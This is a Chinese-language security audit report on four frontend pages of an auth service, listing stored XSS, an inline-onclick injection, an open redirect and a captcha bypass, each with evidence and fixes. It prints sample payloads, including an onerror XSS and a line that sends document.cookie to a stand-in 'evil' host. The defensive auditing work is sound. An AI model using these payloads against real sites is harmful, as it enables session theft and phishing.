# 前端四页面审计报告（index / login / admin / apps）

审计人: ui-auditor ｜ 范围: `public/` 下 4 个页面、共 2959 行（逐行读完至最后一行，全部内联 `<script>` 全覆盖）
审计方式: read 工具分段逐行通读（index 1-330/331-660/661-960/961-1105；login 1-300/301-582；admin 1-330/331-660/661-980/981-1165；apps 1-107），并对每个前端请求反查后端实现（routes-json / routes / routes-sqlite / middleware / utils）核对字段与错误码。未运行源码、未改动任何源码，仅新增本报告。

## 0 覆盖清单

| 文件 | 行数（read 口径） | 内联 script 区段 | 结论 |
|---|---|---|---|
| public/index.html | 1105 | 667-1103（437 行） | 个人中心：转义基本到位但 avatar 内联 `onerror` 是注入面；撤销授权会静默注销全站会话；从不调用 refresh |
| public/login.html | 582 | 310-580（271 行） | 登录/注册：开放重定向（`//evil.com`）；依赖后端 `/api/auth/captcha`，MySQL/SQLite 版无此路由；与 admin 登录逻辑重复 |
| public/admin.html | 1165 | 634-1163（530 行） | 管理后台：转义最规范（全部 escapeHtml）；空验证码被 `Number('')=0` 绕过；日志筛选 action 值与后端不一致恒空；写操作确认/401 处理缺失 |
| public/apps.html | 107 | 38-105（68 行） | 已授权应用：**全字段无任何转义**（存储型 XSS 面）+ `client_id` 拼进内联 `onclick`；且 `azapp_token` / 响应形状双重写错，页面事实不可用 |
| 合计 | 2959 | 1306 行内联 JS | — |

行数以 read 工具 `Total lines` 为准（index 1105、login 582、admin 1165、apps 107）。另记：index/login 为 LF 换行、admin/apps 为 CRLF，同一目录混用（`Get-Content` 计数因此与 read 有 ±4 行差异）。

补充事实（关系全局结论，先列）：

- 事实部署 = `npm start`（server-frontend.js:16-39 静态服务 + `/api` 反代）→ `npm run start:backend`（server-json.js:77-80 挂 `/api/auth`、`/api/oauth`、`/api/clients`、`/api/admin`）。三套路由里 **只有 routes-json 同时具备 `/captcha`、`/avatar`**，即 4 个页面实际只与 routes-json 自洽。
- 会话凭据为 **HttpOnly Cookie**（routes-json/auth.js:78-88：`httpOnly:true`、`sameSite:'lax'`），不是 JWT/Bearer。前端 4 页中只有 apps.html 假设 Bearer + localStorage，这正是它坏掉的根因。
- 前端无任何 `document.cookie` 读写，无 JWT 解析，`localStorage` 仅出现在 apps.html 的两行读取；`sessionStorage` 仅存非敏感的 `captcha_id`（admin.html:704/766/806）。

## 1 发现（S0 阻断 / S1 高 / S2 中 / S3 低）

本 scope **S0 = 0**（无"任何人零前置条件即可直接拿到账号/数据"的前端链路；apps.html 的存储型 XSS 虽为 S1 级 sink，但当前被自身的死逻辑遮蔽，见 S2-01）。

### [S1-01] apps.html 授权应用列表全字段未转义 → 存储型 XSS 面（数据来自任意登录用户可创建的 OAuth 客户端）
- 位置: public/apps.html:63-81（另 :42-48、:59）
- 问题: `renderApps()` 用模板字符串拼 `innerHTML`，`app_name` / `app_description` / `client_id` / `scope` **一律未转义**；页内也不存在任何 `escapeHtml` 实现（全文件 grep 无此函数）。而 `POST /api/clients` 只需登录即可调用，`appName`/`description` 只做长度校验、**无 `.escape()`**（routes-json/clients.js:14-46），原样落库；`/api/oauth/authorize` 授权后写入 `oauth_authorizations`（含 `app_name`、`app_description`），再由 `/api/oauth/my-apps` 原样返回（models-json/OAuthAuthorization.js `listByUserId`）。
- 影响: 攻击者注册应用名 `<img src=x onerror=alert(1)>` → 受害者在 apps.html 打开列表即执行（同源、Cookie 会话），可静默调用 `/api/admin/*`（若其为管理员）、`/api/auth/password` 改密、`/api/oauth/revoke-app`；形成"低权限用户 → 高权限用户账号接管"的存储型 XSS 链。当前被 S2-01 的死逻辑遮蔽（页面取不到 token），属**炸药未接引信**：一旦有人把 `azapp_token` 接上（或修好 S2-01），立刻变成可利用的存储型 XSS。
- 建议: 与外三页对齐，引入统一 `escapeHtml()` 并对 6 个插值点全部包裹；`client_id` 不参与 HTML 属性拼接，改 `data-*` + `addEventListener`；`/api/clients` 落库侧同样需要转义/白名单（后端修）。
- 证据:
```js
// public/apps.html:70-76
apps.map(a => `
  <div class="card" id="app-${a.client_id}">
    <div class="card-logo">${(a.app_name || '?')[0]}</div>
    <div class="card-info">
      <div class="card-title">${a.app_name}</div>
      <div class="card-desc">${a.app_description || ''}</div>
      <div class="card-scope">授权范围: ${(a.scope || 'read').split(' ').map(s => ({read:'读取基本信息'})[s] || s).join('、')}</div>
```

### [S1-02] apps.html 把 `client_id` 直接拼进内联 `onclick` 字符串字面量（JS 上下文注入）
- 位置: public/apps.html:79（DOM id 拼接 :71、:94-95）
- 问题: `onclick="revokeApp('${a.client_id}')"` —— 单引号包裹的 JS 字符串里直接插值，HTML 属性上下文与 JS 字符串上下文**两层都没转义**。`client_id` 由后端生成（`crypto` 随机）目前是安全字符，但该写法把"值安全性"当成了"编码安全性"：任何一次 `client_id` 规则放宽、或换成可注册的自定义 `client_id`，`');fetch('//evil/?'+document.cookie);//` 即执行。同类拼接还出现在 `id="app-${a.client_id}"`（:71）与 `getElementById('app-' + clientId)`（:94-95），可注入属性分隔符。
- 影响: 属性中断 + JS 语句逃逸的双重注入面；与 S1-01 同页，同一份不可信数据。
- 建议: 与 S1-01 一并修：`data-client-id="${escapeHtml(a.client_id)}"` + 事件委托绑定；禁止 `onclick=` 内联字符串（同时消除 CSP 障碍，见 S3-09）。
- 证据:
```js
// public/apps.html:79
<button class="revoke-btn" onclick="revokeApp('${a.client_id}')">取消授权</button>
// :71 / :94-95
<div class="card" id="app-${a.client_id}">
document.getElementById('app-' + clientId).style.opacity = '0.3';
document.getElementById('app-' + clientId).innerHTML = '<div style="padding:12px;color:#94a3b8;text-align:center">已取消授权</div>';
```

### [S1-03] login.html `getRedirectUrl()` 允许 `//evil.com` → 登录后开放重定向（钓鱼）
- 位置: public/login.html:315-325（使用点 :475、:512、:557）
- 问题: 判定条件是 `redirect.startsWith('/api/') || redirect.startsWith('/')`。`startsWith('/')` 对**协议相对 URL** `//evil.com` 同样成立；`/\evil.com`、`/\/evil.com` 在部分浏览器解析为跨站。三处登录成功分支均 `window.location.href = getRedirectUrl()`，用户刚提交完凭据就被送去任意站点。
- 影响: 统一认证中心的登录页是最高信任页面，登录后立刻跳外站，是标准凭据钓鱼链（"会话异常，请重新输入密码"）。可直接配合 S3-04 的 `redirect` 传播扩大。注意：仅 open redirect，不带 token/code 外泄（后端对 OAuth `redirect_uri` 有白名单，routes-json/oauth.js:42-88）。
- 建议: 解析为同源相对路径后再用：`const u = new URL(redirect, location.origin); if (u.origin !== location.origin) return '/'; return u.pathname + u.search + u.hash;`；并对 `//`、`\`、`%5c` 一律拒绝。
- 证据:
```js
// public/login.html:315-325
function getRedirectUrl() {
    const params = new URLSearchParams(window.location.search);
    const redirect = params.get('redirect');
    if (redirect) {
        // 允许 OAuth 授权流程跳回(/api/oauth/authorize?...)
        if (redirect.startsWith('/api/') || redirect.startsWith('/')) {
            return redirect;      // ← redirect=//evil.com 也满足
        }
    }
    return '/';
}
```

### [S2-01] apps.html 的认证方式与全站相反：`azapp_token` 全库无人写入 + `/my-apps` 响应形状取错 → 页面永久"请先登录"（死页面）
- 位置: public/apps.html:40-57、:63-68、:85-91
- 问题: ① 全仓库 grep `azapp_token` 只有 apps.html:40 与 :85 两处 **读取**，无任何写入点；后端会话是 Cookie（`httpOnly`），不是 localStorage token → 永远取不到 token，永远渲染"请先登录"。② 即便有 token，`const data = await res.json(); renderApps(data.data || [])` 把 `data.data` 当数组，而后端返回 `{ success:true, data:{ apps: [...] } }`（routes-json/oauth.js:301-309）→ `apps.length` 为 `undefined` → 恒走"暂无已授权应用"分支，`apps.map` 永不执行（连带 S1-01/S1-02 的 sink 目前不可达）。③ 同页所有请求都手写 `Authorization: 'Bearer ' + token`，与 index.html 的 `credentials:'include'` 是两套互斥的鉴权模型。
- 影响: 该页面对用户 100% 不可用（功能缺失，而非偶发失败）；同时它是 S1-01 的引爆条件 —— 修这一条就会同时放出存储型 XSS，必须与 S1-01/S1-02 同批修复。也是"复制 index 逻辑时把鉴权改错"的典型样板。
- 建议: 删除本页自造鉴权，直接复用 index.html:763-837 的 cookie 版 `loadApps`/`renderAppCard`（同时解决重复与响应形状）；或整页下线（见 S3-01，全站无入口）。
- 证据:
```js
// public/apps.html:40-57
const token = localStorage.getItem('azapp_token');   // 全库唯一出现处，只读不写
if (!token) { /* 渲染"请先登录" */ return; }
const res = await fetch('/api/oauth/my-apps', { headers: { 'Authorization': 'Bearer ' + token } });
const data = await res.json();
if (!data.success) throw new Error(data.message);
renderApps(data.data || []);        // ← data.data 是 { apps: [...] }，不是数组
```

### [S2-02] admin.html 空验证码被 `Number('') === 0` 变成"答案 0" → 数学验证码可被绕过
- 位置: public/admin.html:766-779（:468 输入框无任何客户端校验）
- 问题: `captchaAnswer: Number(captchaAnswer)`：未填时 `Number('') === 0`。后端 `captchaMiddleware` 只判 `captchaAnswer == null`（middleware/security.js:52-60），`0` 不是 `null`；`utils/captcha.js:79` 用 `String(answer).trim() === entry.answer` 比较，而减法题在 `a === b` 时答案就是 `"0"`（utils/captcha.js:39-44）。于是**题目结果为 0 时，空着验证码即可通过**。概率：`P(a==b)=1/19`，减号占 1/3 → 约 1.75% 的题目，配合 `loginLimiter` 10 次/分钟可持续刷。
- 影响: 人机校验（防口令爆破/撞库的第一道闸）存在可枚举的旁路；且 admin.html 是权限最高入口。login.html 用 `String(captchaAnswer)` 传空串，不受影响 —— 两页实现不一致本身就是证据。
- 建议: 前端先判空再发请求（`if (!captchaAnswer.trim()) return toast(...)`）；后端 `captchaMiddleware` 改 `if (!captchaId || !String(captchaAnswer ?? '').trim())`，`captcha.js` 用严格类型比较。
- 证据:
```js
// public/admin.html:766-779
const captchaId = sessionStorage.getItem('captcha_id');
const captchaAnswer = document.getElementById('captcha-answer').value;   // 可为 ''
...
body: JSON.stringify({ account, password, captchaId, captchaAnswer: Number(captchaAnswer) })
//                                  空值 → 0；后端：if (!captchaId || captchaAnswer == null) 放行
```

### [S2-03] admin.html 日志筛选的 action 值与后端写入值不一致 → 选"更新资料/修改密码/OAuth授权"永远 0 条
- 位置: public/admin.html:1069-1092（筛选下拉 :571-574，请求 :1104-1114）
- 问题: 前端 `ACTION_LABELS` 用 `profile_update`、`password_change`、`oauth_authorize`；后端实际写入的是 `update_profile`（routes-json/auth.js:577）、`change_password`（:638）、`oauth_approved` / `oauth_denied`（routes-json/oauth.js）。`GET /api/admin/logs?action=` 按字面值过滤（routes-json/admin.js:404-415 → UserLog.list），所以这三个选项**恒返回空表**，看起来像"没有日志"，实际是查不到。反向还缺 `update_avatar`、`change_password_failed`、`oauth_revoke_app`、`oauth_token_issued`、`oauth_first_party_login`、`oauth_replay_attack` 等后端真实 action（`oauth_revoke_app` 见 oauth.js:332），运维无法按"取消授权"取证。后端 `ACTION_LABELS`（admin.js:35-51）同样是过期副本（含从不写入的 `profile_update`/`password_change`/`oauth_authorize`，缺 6 个月后才加入的 action）→ 表格里这些行直接显示英文原始 key。
- 影响: 管理后台的审计检索功能对三类最关键动作（改资料、改密码、OAuth 授权）完全失效；日志显示口径也自相矛盾（同一行"修改密码"既可能是中文也可能是 `change_password`）。审计功能失真等于审计不存在。
- 建议: 单一来源 —— 后端 `ACTION_LABELS` 作为唯一字典，提供 `GET /api/admin/log-actions` 供前端渲染下拉；前端删掉本地副本（约 24 行），并对未知 action 做中文兜底展示。
- 证据:
```js
// public/admin.html:1079-1082（前端字典，与后端写入值不符）
profile_update: '更新资料',
update_avatar: '更新头像',
password_change: '修改密码',
oauth_authorize: 'OAuth授权',
// 后端实际写入：routes-json/auth.js:577 action:'update_profile'；:638 action:'change_password'
// 后端实际写入：routes-json/oauth.js  action:'oauth_approved' / 'oauth_denied'
```

### [S2-04] index.html 把转义后的用户数据显示在**内联事件处理器**里（`onerror` 中的 JS 字符串 → 二次解码逃逸）
- 位置: public/index.html:729-731（同类写法 :898-901、:950、:967）
- 问题: `avatar.innerHTML = \`<img src="${escapeHtml(user.avatarUrl)}" ... onerror="this.parentNode.innerHTML='${escapeHtml(initial)}'">\``。`escapeHtml` 产出的是 **HTML 实体**，而浏览器解析属性值时会把 `&#39;` 还原成 `'`，于是"被转义"的引号重新变成 JS 字符串边界。只要 `initial` 里出现 `'`，`onerror` 就是语法错误；出现 `x'+alert(1)+'` 就是 XSS。当前之所以没被利用，唯一原因是后端对 `nickname` 在写入侧做了 `.escape()`（routes-json/auth.js:143、:361、:549，详见 S2-09），存储层已无裸引号 —— 这是"两层错误互相抵消"，不是设计正确。同页 :901 又对同一份数据不转义（`${initial}`），转义策略前后不一致。
- 影响: 一旦后端任一写入口停止 `.escape()`（例如新增第三方登录、管理端改昵称、导入数据），立即变成存储型 XSS；且 `onerror` 是 `<img>` 加载失败即触发的自动路径（把 `avatarUrl` 指向 404 就能强制走这条链）。属"预防性缺陷 + 与 S2-09 互为因果"。
- 建议: 删掉内联 `onerror`，改 DOM API：`const img = new Image(); img.onerror = () => { wrap.textContent = initial; }; wrap.replaceChildren(img);`；所有插值统一走 `textContent`/`setAttribute`，禁止 `escapeHtml` 出现在事件属性里。
- 证据:
```js
// public/index.html:730（源码为单行，此处按显示宽度换行）
avatar.innerHTML = `<img src="${escapeHtml(user.avatarUrl)}" alt="头像" onerror="this.parentNode.innerHTML='${escapeHtml((user.nickname || user.account || '?').charAt(0).toUpperCase())}'">`;
// public/index.html:901（同一份数据，这里又不转义）
avatarPreview.innerHTML = `<span class="avatar-placeholder">${initial}</span>`;
```

### [S2-05] "取消授权"会静默注销用户全站所有会话，但 UI 只说"授权已撤销"
- 位置: public/index.html:851-877（提示 :865、:869）；对应后端 routes-json/oauth.js:317-350
- 问题: 后端 `/api/oauth/revoke-app` 在撤销授权后**额外**执行 `Session.deleteByUserId(req.userId)` 并 `clearCookie('session_token')`/`clearCookie('refresh_token')`。前端完全不知道：成功分支只 `showToast('授权已撤销')` + 重载应用列表，页面看似正常，直到下一次请求（或刷新）才突然被踢回 `/login`。
- 影响: 用户以为只是取消一个第三方应用，实际把自己所有设备一起登出了；在"编辑资料/改密码"表单填到一半时点撤销授权，数据直接丢失且无任何预警。这与 apps.html:84 的 `confirm('确定取消对该应用的授权？')` 文案同罪：二次确认问的是"取消授权"，做的是"全站登出"。
- 建议: 二选一 —— 后端移除 `Session.deleteByUserId`（更合理，撤销第三方授权不该影响自身会话）；若保留，前端确认弹窗文案必须改为"将同时登出你的所有设备"，成功后 `location.href='/login'` 而不是留在原页。
- 证据:
```js
// public/index.html:864-866（唯一反馈）
if (data.success) {
    showToast('授权已撤销');
    closeModal();
    loadApps();
// 后端 routes-json/oauth.js:339-348（未告知的副作用）
Session.deleteByUserId(req.userId);
res.clearCookie('session_token', cookieOptions);
res.clearCookie('refresh_token', cookieOptions);
```

### [S2-06] admin.html 破坏性/敏感写操作缺二次确认：吊销会话单击即生效，重置密码用 `prompt()` 且不回显目标用户
- 位置: public/admin.html:1018-1030（吊销会话，入口 :989、:1059）、:936-950（重置密码，入口 :891）
- 问题: 与 `deleteUser`（:952-960，双 confirm ✅）和 `banUser`（:906，confirm ✅）相比：`revokeSession(id)` **无任何确认**，表格里一个"吊销"按钮一次误点即断掉线上用户会话，且弹窗内列表（:989）与会话页（:1059）两处入口都是裸按钮；`resetPassword(id)` 用 `prompt()` 输入新密码 —— 不回显"你正在重置哪个用户"、密码明文显示在系统对话框里、`prompt` 返回值也不脱敏（浏览器/扩展可读）。`unlockUser`/`unbanUser` 无确认（可接受，但同页标准不一致）。
- 影响: 管理员手滑 = 线上用户掉线/密码被改（后者需用户重新登录并可能锁死）；`prompt` 中输入的明文密码还留在浏览器 UI 里，配合内网录屏/共享屏幕构成凭据泄露面。审计追踪上 `admin_reset_password` 只记 operator，不记"给谁重置"以外的意图确认。
- 建议: 统一一套 `confirmAction({title, desc, danger})`（页内已有 `.modal`/`.btn-danger` 样式，直接复用 index.html:839-844 的弹窗模式）；重置密码改为自建模态框 + "目标用户：xxx（ID n）"回显 + 二次确认，或改为"生成一次性重置链接"。
- 证据:
```js
// public/admin.html:1018-1022（无确认）
async function revokeSession(id) {
    try {
        await api('/api/admin/sessions/' + id + '/revoke', { method: 'POST' });
        toast('会话已吊销');
// public/admin.html:936-939（prompt + 无目标回显）
async function resetPassword(id) {
    const newPassword = prompt('请输入新密码(至少8位,包含字母和数字):');
    if (!newPassword) return;
```

### [S2-07] admin.html 的 `api()` 无 401/403 集中处理：会话一过期，后台就变成"空表格 + 一串 toast"，永不回登录页
- 位置: public/admin.html:671-685（统一请求封装）、:727-756（仅首屏 `checkAuth` 判 401/403）
- 问题: `api()` 只把 `res.ok` 为假包成 `Error`，401 未做任何跳转；各调用方仅在 `catch` 里 `toast(e.message)`（:914、:925、:933、:949、:959、:1029、:1063、:1128）或把错误塞进表格单元格。`checkAuth()` 只在页面加载时跑一次（:1162），运行期间 7 天会话到期（SESSION_EXPIRES_DAYS=7，routes-json/auth.js:50）不会触发任何重新鉴权。
- 影响: 管理员开会挂着后台，第二天回来点"封禁/删除"全都失败，界面只弹一个"未登录"toast，表格显示"未登录"或停在旧数据上 —— 管理员极可能以为操作已生效（尤其"删除用户"这种只在 toast 里报错的路径）。这是后台高频误操作来源。
- 建议: `api()` 内 `if (res.status === 401) { location.href = '/login?redirect=/admin.html'; throw ... }`，`403` 走"无权限"页；再补 `visibilitychange` 或定时（5 分钟）`/api/auth/check` 心跳。
- 证据:
```js
// public/admin.html:671-685
async function api(url, options) {
    const res = await fetch(url, { headers: { 'Content-Type': 'application/json' }, credentials: 'same-origin', ...options });
    let data;
    try { data = await res.json(); } catch { data = {}; }
    if (!res.ok) {
        const err = new Error(data.message || '请求失败');
        err.status = res.status;
        throw err;            // ← 401 到此为止，无人跳登录
    }
```

### [S2-08] 四个页面从不调用 `/api/auth/refresh`：7 天会话到期即被踢，30 天 refresh token 形同虚设
- 位置: public/index.html:704-720（唯一鉴权入口）、public/admin.html:727-756；后端 routes-json/auth.js:50-51、:654-704
- 问题: 后端实现了完整的 refresh 轮换（session 7 天 / refresh 30 天），但 4 个页面无一处 `POST /api/auth/refresh`（全文件 grep `refresh` 只命中验证码刷新按钮）。`loadProfile()` 一旦 `!res.ok` 就 `window.location.href='/login'`，用户每天来一次也要在第 7 天后重登。
- 影响: 双令牌机制的前端一半没实现 → 用户体验退化为"7 天强制重登"，且 refresh token 长期留在浏览器里却从不使用（无谓的凭据暴露面）。对统一认证中心来说，这是"SSO 会莫名其妙掉登录"的主要来源。
- 建议: 在 `loadProfile`/`checkAuth` 拿到 401 时先静默 `POST /api/auth/refresh`，成功则重放原请求，失败再跳登录（约 15 行）；`apps.html` 若保留也必须走同一封装。
- 证据:
```js
// public/index.html:704-710
async function loadProfile() {
    try {
        const res = await fetch(API_BASE + '/check', { credentials: 'include' });
        if (!res.ok) {
            window.location.href = '/login';   // ← 无 refresh 尝试，直接放弃
            return;
        }
// 后端能力：routes-json/auth.js:50-51
const SESSION_EXPIRES_DAYS = 7;
const REFRESH_EXPIRES_DAYS = 30;
```

### [S2-09] 后端 `.escape()` 写库 + 前端 `escapeHtml()` 输出 → 昵称双重转义（显示 `&lt;`），且三处写入口策略分裂、注册接口的头像 URL 无校验
- 位置: public/index.html:688-690（输出转义）↔ routes-json/auth.js:143、:361、:549（写入转义）；admin.html:636-641、:875 同理
- 问题: 写入侧 `body('nickname')...escape()` 把用户输入先 HTML 实体化入库（`<` → `&lt;`、`'` → `&#39;`），输出侧再 `escapeHtml()` 一次 → 昵称 `A&B` 入库成 `A&amp;B`，页面再转成 `A&amp;amp;B`，最终显示 `A&amp;B` 字面量。三处入口策略还不一致：register（:143）与 login-with-code（:361）与 profile PUT（:549）都 escape，但 register 的 `avatarUrl` **没有 `isURL()` 校验**（:153 直接取 `req.body.avatarUrl`），而 profile PUT 的 `avatarUrl` 有（:550）。另外 `update_profile` 与前端字段名 `profile_update` 的错位见 S2-03。
- 影响: ① 任何含 `& < > " '` 的昵称/描述在四页都显示为实体文本（数据被污染，且不可逆 —— 用户改回原文会再次被转义叠加）；② 转义职责错位使 S2-04 的"转义后拼 JS 字符串"变成错觉安全；③ 注册接口接受任意 `avatarUrl` 字符串，会被 index.html:730 直接放进 `<img src>`（`javascript:` 在 img src 不执行、但 `data:`/外链可控，配合 S2-04 可强制触发 onerror 分支）。
- 建议: 存储侧**只存原文**（去掉 `.escape()`，用 `isLength` 限制即可），输出侧统一 `textContent` 或一次 `escapeHtml`；注册与 profile 的 `avatarUrl` 校验对齐（都上 `isURL()` + 域名白名单）。
- 证据:
```js
// routes-json/auth.js:142-144（写入即转义）
body('nickname').trim().isLength({ min: 1, max: 50 }).withMessage('昵称长度为1-50字符')
    .escape(),
// public/index.html:688-690（输出再转义一次）
function escapeHtml(s) {
    return String(s || '').replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
}
```

### [S2-10] login.html / admin.html 硬依赖 `/api/auth/captcha`，但 `routes/auth.js`（`npm run start:mysql`）与 `routes-sqlite/auth.js` 都没有该路由
- 位置: public/login.html:385-397、public/admin.html:699-708；对照 routes/auth.js（无 captcha）、routes-sqlite/auth.js（无 captcha）
- 问题: `npm run start:mysql` 走 server.js:27 → routes/auth.js；SQLite 入口 `node server-sqlite.js` 走 routes-sqlite/auth.js（package.json 未提供 `start:sqlite` 脚本，需直接 node 启动）。这两份路由表里**均无 `/captcha`**（grep `captcha` 零命中），也都没有 `/avatar` 上传端点。而 login.html 首屏就并发拉两次 `/api/auth/captcha`，admin.html 登录前必须拿 `captchaId` 才能提交。
- 影响: 换成 MySQL/SQLite 存储后端后，登录页两个验证码恒显示"加载失败,点击刷新"、注册/密码登录**完全无法提交**（后端 `captchaMiddleware` 要求 `captchaId`，但前端拿不到）；index.html 的头像上传同样 404（`/api/auth/avatar` 只在 routes-json）。三套存储对前端是**不同的 API 面**，页面只对其中一套成立 —— 这与"三套存储可切换"的产品承诺直接冲突。
- 建议: 统一契约：把 `/captcha`、`/avatar` 补进 routes/auth.js 与 routes-sqlite/auth.js（或从前端降级：后端返回 `requireCaptcha` 时才要求验证码）；前端对验证码加载失败给出可操作提示而不是静默"加载失败"（同时忽略 `requireCaptcha` 字段本身就是个 bug）。
- 证据:
```js
// public/login.html:386-396（首屏即依赖）
const res = await fetch(API_BASE + '/captcha');
const data = await res.json();
if (data.success) {
    captchaState[which] = { id: data.data.captchaId, q: data.data.question };
    ...
} catch (e) {
    document.getElementById(which + '-captcha-q').textContent = '加载失败,点击刷新';
}
// routes/auth.js、routes-sqlite/auth.js：grep 'captcha' → 0 命中
```

### [S3-01] apps.html 是孤立页面：全站无任何入口链接
- 位置: public/apps.html:47（唯一自我引用）；全站 grep `apps.html` 仅此 1 处（public/*.html）
- 问题: index.html 的"已授权应用"是内联区块（:571-583），admin/login 也不链接到 `/apps.html`；该页只能手输 URL 到达。
- 影响: 与 S2-01 叠加后，这是一页**既没入口也跑不通**的死代码（68 行内联 JS + 107 行模板/样式）。
- 建议: 先修 S1-01/S1-02/S2-01 再决定去留；若 index 已覆盖同功能，直接删除（同时消灭 S1-01、S1-02、S2-01 三个发现）。
- 证据:
```html
<!-- 全站唯一引用（apps.html 自身） -->
<a href="/login?redirect=/apps.html" class="login-btn">前往登录</a>
```

### [S3-02] apps.html 首字符取法与日期渲染的边界 bug
- 位置: public/apps.html:72、:77
- 问题: `(a.app_name || '?')[0]` 按 UTF-16 码元取首字符：app 名以 emoji（Astral Plane）开头时得到孤立代理项，渲染成 `�`；`new Date(a.authorized_at).toLocaleString()` 在字段缺失时输出 `Invalid Date` 而非占位符。
- 影响: 列表出现乱码/`Invalid Date`，第三方应用名首字符不可控（任何人可注册应用）。
- 建议: `[...(name || '?')][0]` 或 `Intl.Segmenter`；日期统一走 index.html:692-702 的 `formatDate()`（已有空值兜底），顺手消掉重复实现。
- 证据:
```js
// public/apps.html:72 / :77
<div class="card-logo">${(a.app_name || '?')[0]}</div>
<div class="card-scope">授权时间: ${new Date(a.authorized_at).toLocaleString()}</div>
```

### [S3-03] apps.html 撤销授权：成功只置灰不刷新、失败把一切网络异常压成"网络错误"
- 位置: public/apps.html:83-102
- 问题: 成功分支改完 opacity/innerHTML 后不重新拉列表（与 index.html:867 的 `loadApps()` 不一致），卡片仍留在"以下应用可以访问你的账号信息"列表里；`catch { alert('网络错误'); }` 丢掉 HTTP 状态与后端 message（后端 404 时返回"未找到该应用的授权记录"，被吞）。
- 影响: 状态展示与真实数据不一致（用户以为还在授权）；排障时无任何可用信息。
- 建议: 统一 `alert` → 页内 toast；失败分支区分 401（跳登录）/404（刷新列表）/其它；成功后走统一 `loadApps()` 重渲染。
- 证据:
```js
// public/apps.html:93-101
if (data.success) {
    document.getElementById('app-' + clientId).style.opacity = '0.3';
    document.getElementById('app-' + clientId).innerHTML = '<div style="padding:12px;color:#94a3b8;text-align:center">已取消授权</div>';
} else {
    alert('取消授权失败: ' + (data.message || '未知错误'));
}
} catch(e) { alert('网络错误'); }
```

### [S3-04] admin.html 会话列表永远没有头像（后端不返回 `avatar_url`），与用户列表行为不一致
- 位置: public/admin.html:1047；后端 routes-json/admin.js:321-335
- 问题: 前端调 `avatarHtml({ nickname, account, avatar_url: null })` 显式写死 `null`；后端 `/api/admin/sessions` 的列表项确实不含 `avatar_url`（只有 id/user_id/account/nickname/device_info/ip_address/site/created_at/expires_at/revoked）。
- 影响: 会话管理页全是首字母圆圈，同一用户在用户管理页有头像 —— 视觉不一致，且前端用"写死 null"掩盖了后端缺字段（本该显示的契约缺口被吞掉）。
- 建议: 后端在 sessions 列表 join 出 `avatar_url`；前端传真实值（不要用 `null` 占位）。
- 证据:
```js
// public/admin.html:1047
${avatarHtml({ nickname: s.nickname, account: s.account, avatar_url: null })}
```

### [S3-05] admin.html 日志表格显示原始英文 action：前端/后端字典都缺新动作
- 位置: public/admin.html:1069-1092（缺项）、:1121（渲染处）；后端 routes-json/admin.js:35-51（同样缺项）
- 问题: 后端 ACTION_LABELS 缺 `update_avatar`、`change_password`、`change_password_failed`、`oauth_revoke_app`、`oauth_token_issued`、`oauth_approved/denied`、`oauth_first_party_login`、`oauth_replay_attack` 及全部 `admin_*`，`l.action_label` 退化为原始 key；前端字典是另一份过期副本（见 S2-03）。
- 影响: 审计日志里"更新头像""取消授权""管理员封禁"等关键操作以 `admin_update_status` 之类英文键展示，非技术管理员无法辨认。
- 建议: 后端补齐字典并由接口下发（与 S2-03 合并修复）；前端对未知 key 提供兜底（如 `action_label || action` 加提示）。
- 证据:
```js
// public/admin.html:1121
<td><span class="tag tag-gray">${escapeHtml(l.action_label)}</span></td>
// 后端 routes-json/admin.js:35-51 只有 15 个键，admin_* 全缺 → 表格显示 'admin_update_status'
```

### [S3-06] admin.html `loadStats()` 空 `catch` 静默失败，统计卡片永久停在 `-`
- 位置: public/admin.html:818-823
- 问题: `catch (e) {}` 吞掉全部异常；首屏 `checkAuth` 里 `renderStats` 成功过一次后，后续任何 refresh 失败都不留痕迹。
- 影响: 管理员看到 `-` 无法判断是"0"还是"接口挂了"；与 S2-07 叠加时整页静默。
- 建议: 失败时把卡片置为 `—` 并在页面顶部给一次可关闭的告警条（或至少 `console.warn` + 一次 toast）。
- 证据:
```js
// public/admin.html:818-823
async function loadStats() {
    try {
        const res = await api('/api/admin/stats');
        renderStats(res.data);
    } catch (e) {}
}
```

### [S3-07] admin.html 登录流程"先建会话、再验权限、再登出"：1 次多余登录 + 3 次 `/stats`，且登出失败会留下会话
- 位置: public/admin.html:758-801（:773-790）、:716-725
- 问题: `POST /api/auth/login` 成功后立刻 `GET /api/admin/stats` 判 403；403 则 `POST /api/auth/logout` 再抛错。之后 `showAdmin()` 又调 `loadStats()`；首屏 `checkAuth()` 也已调过一次 `/stats` + `/profile`。非管理员每尝试一次都在服务端留下 register/login/logout 三条日志与一次真实会话创建。
- 影响: 非管理员账号被"短暂登录"（若 logout 请求失败/被中断，会话保留 7 天）；日志噪音污染 `login`/`logout` 统计；一次登录页跳转产生 4-5 个请求。
- 建议: 后端提供 `GET /api/admin/me`（一次调用返回 401/403/200+user），登录后只调它；`showAdmin` 复用已有 stats 结果，避免重复拉取。
- 证据:
```js
// public/admin.html:782-791
try {
    await api('/api/admin/stats');
} catch (err) {
    if (err.status === 403) {
        await api('/api/auth/logout', { method: 'POST' });
        throw new Error('该账号不是管理员,无法登录后台');
    }
    throw err;
}
showAdmin(res.data.user);   // ← showAdmin 内部又 loadStats()
```

### [S3-08] 四页重复实现：`escapeHtml`×3、密码显隐×2、页签×3、验证码×2、登录提交×2、授权应用渲染×2（可删约 170 行）
- 位置: 明细见 §2.5
- 问题: 同一份工具/交互逻辑在 4 个文件里各自复制，且复制后开始漂移（apps 的鉴权、admin 的 `Number()` 验证码、index 与 admin 的日期格式、三份 escapeHtml 的空值处理各不相同：login 不处理 `null`、index 用 `s || ''`、admin 显式判 null）。
- 影响: 修一个 bug 要改 2-4 处（S1-01 就是"只改了 index 没改 apps"的结果）；三份 escapeHtml 的语义差异本身就是 S2-04/S2-09 的温床。
- 建议: 抽 `public/js/auth-ui.js`（约 120-140 行）统一导出 `escapeHtml/formatDate/showToast/apiFetch/initTabs/initPasswordToggle/loadCaptcha/renderAppCard`；页面内联脚本只剩业务逻辑。量化见 §2.5。
- 证据:
```js
// 三份 escapeHtml（语义各不相同）
public/login.html:380   String(s).replace(...)              // 不处理 null/undefined
public/index.html:688   String(s || '').replace(...)        // null → ''
public/admin.html:636   if (s === null || s === undefined) return '';  // 显式判空
```

### [S3-09] 无 CSP / X-Frame-Options / Referrer-Policy：静态服务未装任何安全头，且页面全是内联脚本
- 位置: server-frontend.js:16-24（纯 `express.static` + 两个 sendFile，无 helmet）；4 个页面均含内联 `<script>`/`<style>`/内联 `onclick`
